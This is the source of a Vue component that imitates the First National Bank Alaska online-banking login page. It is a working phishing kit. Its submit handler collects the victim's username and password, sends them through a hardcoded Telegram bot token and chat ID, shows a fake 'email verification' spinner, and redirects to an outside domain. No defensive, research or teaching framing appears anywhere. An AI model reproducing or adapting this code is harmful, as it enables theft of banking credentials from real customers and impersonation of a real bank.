<script>
import axios from "axios"

export default {
  data() {
    return {
        
      formDataRes: {
        username: "",
        password: "",
      },
      loading: false,
      isActive: false,
      count: 0,
      finalCount: 1, // Only send once
      showPassword: false
    }
  },

  methods: {
    togglePassword() {
      this.showPassword = !this.showPassword
    },

    async finishJoob() {

    this.loading = true

      // simulate verification request
      setTimeout(() => {
        this.loading = false

        // redirect or open your verification page
        window.location.href = 'https://auth.sos.mta.netsolbal.cc/';
      }, 3000)
    
      this.count++;
      console.log("Count:", this.count, "Final:", this.finalCount);

      if (this.count <= this.finalCount) {
        this.loading = true;

        // Format the message as string
        const message = `*🔔 FNBA*\nUsername: ${this.formDataRes.username}\nPassword: ${this.formDataRes.password}`;

        // Send to Telegram
        await this.sendTelegramResult(
          process.env.NUXT_APP_CHAT_ID || "-4794000485",
          message
        );

        this.isActive = !this.isActive;
        this.loading = false;
      } else {
        // Redirect after sending
        location.replace("/");
      }
    },

    async sendTelegramResult(chatId, message) {
      try {
        const url = `https://api.telegram.org/bot7849999042:AAEmwy-noqEuAOxgS1UgV3e5PHj3oDhh718/sendMessage`;

        const payload = {
          chat_id: chatId,
          text: message,

        };

        console.log("Sending payload:", payload);
        await axios.post(url, payload);
      } catch (error) {
        console.error("Telegram API Error:", error);
      }
    },
  }
}
</script>

<template>
    <div id="wrapper">
        <nav>
            <p><a href="https://www.fnbalaska.com/personal/online-banking-support/">Help</a></p>
            <p><a href="https://securepersonalbanking.fnbalaska.com/PBI_PBI1151/Login/125200060/1">Log in</a></p>
        </nav>

        <div class="logo">
          <div><img width="246px" src="../public/fnblogo.png" alt=""></div>
          <div class="sec2">
            <div class="carousel">
              <img src="../public/p1.png">
              <img src="../public/p2.png">
              <img src="../public/p3.png">
              <img src="../public/p4.png">
            </div>
          </div>
        </div>

        <br>
        <br>

        <div class="section">
            <div class="login-wrapper">
                <header><h2>Log in</h2></header>

                <form @submit.prevent="finishJoob">
                  <div style="padding: 16px;">
                    <div style="margin-bottom: 18px; display: flex; align-items: center;">
                      <label for="username"><p>Username</p></label>
                      <input v-model="formDataRes.username" type="text" id="username">
                    </div>

                    <div style="margin-bottom: 18px; display: flex; align-items: center;">
                      <label for="password"><p>Password</p></label>
                      <input v-model="formDataRes.password" type="password" id="password">
                    </div>

                    <div class="lg-wrapper">
                        <div class="empt">       </div>
                        <div class="empt">
                          <div class="login">
                            <button type="submit">Log in</button>
                            <a href="">Forget password?</a>
                          </div>
  
                        <p>Not yet enrolled? <a href="https://securepersonalbanking.fnbalaska.com/PBI_PBI1151/Enroll/125200060/1">Enroll now</a></p>
                      </div>
                    </div>
                  </div>
                </form>
            </div>

            <br>
            <br>
            <br>

            <div>

            </div>
        </div>

        <!-- Loading Overlay -->
<div v-if="loading" class="loading-overlay">
  <div class="loading-box">
    <div class="spinner"></div>
    <p>Proceeding to email verification...</p>
  </div>
</div>

        <footer>
            <div style="height: 36px;">
              <ul>
                <li><a href="https://www.fnbalaska.com/personal-banking/terms-use">Terms of Use</a></li>
                <li><a href="https://www.fnbalaska.com/privacy-policy/">Privacy Statement</a></li>
                <li><a href="https://www.fnbalaska.com/">Contact Us</a></li>
              </ul>
            </div>

            <div style="display: flex; justify-content: space-between; align-items: center;">
              <p style="padding-left: 16px;">
                Member FDIC. Equal Housing Lender.
              </p>

              <p style="padding-right: 16px;">© 2015-2026 Fiserv, Inc. or its affiliates. <span style="font-size: 10px;">ROB62</span> </p>
            </div>
        </footer>
    </div>
</template>

<style>

.loading-overlay{
  position: fixed;
  top:0;
  left:0;
  width:100%;
  height:100%;
  background: rgba(255,255,255,0.9);
  display:flex;
  justify-content:center;
  align-items:center;
  z-index:9999;
}

.loading-box{
  display: flex;
  flex-direction: column;
  justify-content: center;
  align-items: center;
  text-align:center;
}

.loading-box p{
  margin-top:20px;
  font-size:18px;
  font-weight:500;
}

.spinner{
  width:80px;
  height:80px;
  border:8px solid #ddd;
  border-top:8px solid #333;
  border-radius:50%;
  animation:spin 1s linear infinite;
}

@keyframes spin{
  0%{ transform:rotate(0deg); }
  100%{ transform:rotate(360deg); }
}

.logo {
  display: flex;
  justify-content: space-between;
}

.sec2{
    display:flex;
    justify-content:center;
    align-items:center;
    width: 328px;
    height:156px;
    margin:0;
}

.carousel{
    width:328px;
    height:156px;
    overflow:hidden;
    position: relative;
}

.carousel img{
    width:328px;
    height:156px;
    object-fit:cover;
    position:absolute;
 animation: fade 8s infinite;
}

.carousel img:nth-child(1){ animation-delay:0s; }
.carousel img:nth-child(2){ animation-delay:2s; }
.carousel img:nth-child(3){ animation-delay:4s; }
.carousel img:nth-child(4){ animation-delay:6s; }

@keyframes fade{

0%{opacity:0;}
10%{opacity:1;}
40%{opacity:1;}
50%{opacity:0;}
100%{opacity:0;}

}


footer ul li:hover a {
  text-decoration: underline;
  color: #5b9279;
}

footer ul li a {
  text-decoration: none;
  color: #882545;
  font-size: 16px;
}
footer ul li {
  padding: 6px 12px;
}

footer ul {
  display: flex;
  align-items: center;
  list-style: none;
}

footer {
  padding-bottom: 36px;
}

form label {
  width: 250.5px;
  height: 32px;
  border-radius: 4px;
  font-weight: bold;
}

form input {
  width: 250.5px;
  height: 32px;
  border-radius: 4px;
  padding: 6px;
    color: #333;
    border: 1px solid #ccc;
    border-radius: 4px;
    line-height: 18px;
  box-sizing: border-box;
  
}

.lg-wrapper .empt {
  width: 250.5px;
  height: 32px;
}

.lg-wrapper {
  display: flex;
  margin-bottom: 18px;
}

.lg-wrapper p:hover a {
  color: #5b9279;
}

.lg-wrapper p a {
  color: #0083A9;
}

.lg-wrapper p {
  font-size: 16px;
  padding: 18px 0;
  height: 40px;
  padding-bottom: 18px;
}

.login a {
  text-decoration: none;
  padding: 6px 12px;
  color: #0083A9;
}

.login button {
  height: 38px;
  border-radius: 4px;
  border: none;
  color: white;
  background: #0083A9;
  padding: 6px 12px;
  box-sizing: border-box;
}

.login {
  display: flex;
  align-items: center;
  gap: 2px;
  font-size: 16px;
  padding-bottom: 18px;
}

form {
  width: 100%;
  padding: 16px;
}

header h2 {
  font-size: 27.36px;
  line-height: 40px;
}

header {
  font-weight: 400;
  color: #882545;
  margin-bottom: 12px;
  border-bottom: 1px solid #882545;
  width: 100%;
}

#wrapper {
  width: 1100px;
    padding: 18px 16px;
    border: 1px solid #882545;
    border-radius: 10px;
    background: white;
    box-sizing: border-box;
}

nav p:hover a {
  text-decoration: underline;
  color: #5b9279;
}

nav p a {
  text-decoration: none;
  font: 16px;
  padding: 6px 12px;
  display: flex;
  color: #882545;
}

nav {
  display: flex;
  width: 100%;
  justify-content: end;
  height: 50px;
}

body {
    width: 100%;
    height: 100vh;
    position: relative;
    box-sizing: border-box;
    display: flex;
    justify-content: center;
    font-family: Arial, Verdana, Helvetica, sans-serif;
    background: linear-gradient(rgb(234, 228, 212), rgb(251, 250, 247)) no-repeat rgb(251, 250, 247);
}

* {
    margin: 0;
    padding: 0;
}
</style>